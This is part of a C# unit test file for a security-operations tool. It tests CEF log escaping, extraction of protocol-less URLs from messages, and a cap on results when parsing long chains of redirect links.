            Actor: @"DOMAIN\analyst=one",
            ActorRole: NineLivesRoles.DetonationOperator,
            AuthMethod: "SAML2",
            SourceIp: "198.51.100.10",
            Action: @"chamber|burn\force",
            ResourceType: "DetonationChamber",
            ResourceId: "chm-1234",
            Outcome: "Denied",
            DetailsJson: "{\"note\":\"a=b\\c\nline2\"}",
            PreviousHash: chain.GenesisHash,
            EntryHash: new string('a', 64));

        var cef = chain.FormatAsCef(entry);

        Assert.StartsWith("CEF:0|NineLives|CyberSOAR|1.0|", cef);
        // Header pipes and backslashes are escaped
        Assert.Contains(@"chamber\|burn\\force|chamber\|burn\\force|8|", cef);
        // Extension backslashes, equals signs, and newlines are escaped
        Assert.Contains(@"suser=DOMAIN\\analyst\=one", cef);
        Assert.Contains(@"msg={""note"":""a\=b\\c\nline2""}", cef);
        Assert.DoesNotContain("\n", cef);
        Assert.DoesNotContain("\r", cef);
    }

    /// <summary>What a mail or chat program makes a link of, and what it does not.</summary>
    [Theory]
    [InlineData("See www.garden-club.org for the plan", "https://www.garden-club.org")]
    [InlineData("See garden-club.org:8443/plan for it", "https://garden-club.org:8443/plan")]
    [InlineData("See garden-club.org/plan.", "https://garden-club.org/plan")]
    [InlineData("\u8BF7\u8BBF\u95EEhttps://garden-club.org/plan", "https://garden-club.org/plan")]
    [InlineData("\u8BF7\u8BBF\u95EEgarden-club.org/plan", "https://garden-club.org/plan")]
    [InlineData("We use ASP.NET/MVC and VB.NET/C# here.", null)]
    [InlineData("ask ana.becker@garden-club.org/office", null)]
    [InlineData("the file src/plan.py/a", null)]
    [InlineData("garden-club.org", null)]
    public void LinkWithoutAProtocol_IsOneInAMessage(string text, string? link)
    {
        var extractor = new IocExtractor();

        Assert.Equal(link is null ? [] : [link], extractor.Extract(text, isMessage: true).Where(i => i.Type == IocType.Url).Select(i => i.Value));
        Assert.All(extractor.Extract(text).Where(i => i.Type == IocType.Url), i => Assert.Contains("://", text, StringComparison.Ordinal));
    }

    /// <summary>Each site that passes its visitors on can lead to another one, and a text can be nothing but such sites.</summary>
    [Fact]
    public void ChainOfRedirects_EndsAfterAFew()
    {
        var chain = string.Concat(Enumerable.Repeat("https://www.google.com/url?q=", 3000)) + "https://garden-club.org/a";

        Assert.InRange(new IocExtractor().Extract(chain).Count, 1, 10);
        Assert.Contains(new IocExtractor().Extract("https://www.google.com/url?q=https://garden-club.org/a"), i => i.Value == "https://garden-club.org/a");
    }
}
